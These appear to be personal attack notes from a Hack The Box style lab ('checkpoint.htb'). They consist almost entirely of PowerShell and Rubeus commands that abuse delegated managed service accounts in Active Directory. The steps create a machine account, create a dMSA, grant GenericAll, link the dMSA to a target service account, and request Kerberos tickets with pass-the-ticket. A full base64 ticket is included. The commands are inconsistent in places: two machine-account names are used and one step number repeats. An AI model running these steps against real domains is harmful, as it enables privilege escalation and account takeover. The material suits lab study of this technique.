```

CHECKPOINT\ryan.brooks {OU=DMSAHolder,DC=checkpoint,DC=htb}

1. Creating the machine account:

New-ADComputer -Name PwnedComputer -SamAccountName "PwnedComputer$" `
-AccountPassword (ConvertTo-SecureString -String "Password123!" -AsPlainText -Force) `
-Enabled $true -Path "OU=DMSAHolder,DC=checkpoint,DC=htb" `
-PassThru -Server "dc01.checkpoint.htb"

2. Requesting the AES-256 Hash (Copy the hash down)
   
.\Rubeus.exe hash /password:Password123! /user:PwnedComputer$ /domain:checkpoint.htb

 
3. Import AD Modules

Import-Module ActiveDirectory

4. Create the DMSA Account: 
   
New-ADServiceAccount -Name "Pwned_User" -DNSHostName "checkpoint.htb" -CreateDelegatedServiceAccount -PrincipalsAllowedToRetrieveManagedPassword "PwnedMachine$" -Path "OU=DMSAHolder,DC=
checkpoint,DC=htb"

4. Setting the ACL for user

$sid = (Get-ADUser -Identity "ryan.brooks").SID
$acl = Get-Acl "AD:\CN=Pwned_User,OU=DMSAHolder,DC=checkpoint,DC=htb"
$rule = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $sid, "GenericAll", "Allow"
$acl.AddAccessRule($rule)
Set-Acl -Path "AD:\CN=Pwned_User,OU=DMSAHolder,DC=checkpoint,DC=htb" -AclObject $acl


5. Setting the ADSI Rules for DMSA account. 
   
Set-ADServiceAccount -Identity Pwned_User -Replace @{
'msDS-ManagedAccountPrecededByLink' = 'CN=SVC_DEPLOY,OU=SERVICEACCOUNTS, DC=checkpoint, DC=htb'
'msDS-DelegatedMSAState' = 2 }


Get-ADServiceAccount -Identity Pwned_User -Properties msDS-ManagedAccountPrecededByLink, msDS-DelegatedMSAState | Select-Object Name, msDS-ManagedAccountPrecededByLink, msDS-DelegatedMSAState


6. We can now ask for the TGT: 

.\Rubeus.exe asktgt /user:PwnedMachine$ /aes256:B954EDB70C0913BFB25D7B2D5F3AF8A81DB0E119736C5BE2E3405437F27FC402 /domain:checkpoint.htb /nowrap

.\Rubeus.exe asktgt /user:PwnedComputer$ /aes256:B954EDB70C0913BFB25D7B2D5F3AF8A81DB0E119736C5BE2E3405437F27FC402 /domain:checkpoint.htb /nowrap

7. Now we can ask for the TGS
.\Rubeus.exe asktgs /targetuser:Pwned_User$ /service:krbtgt/checkpoint.htb /dmsa /opsec /ptt /nowrap /ticket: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
```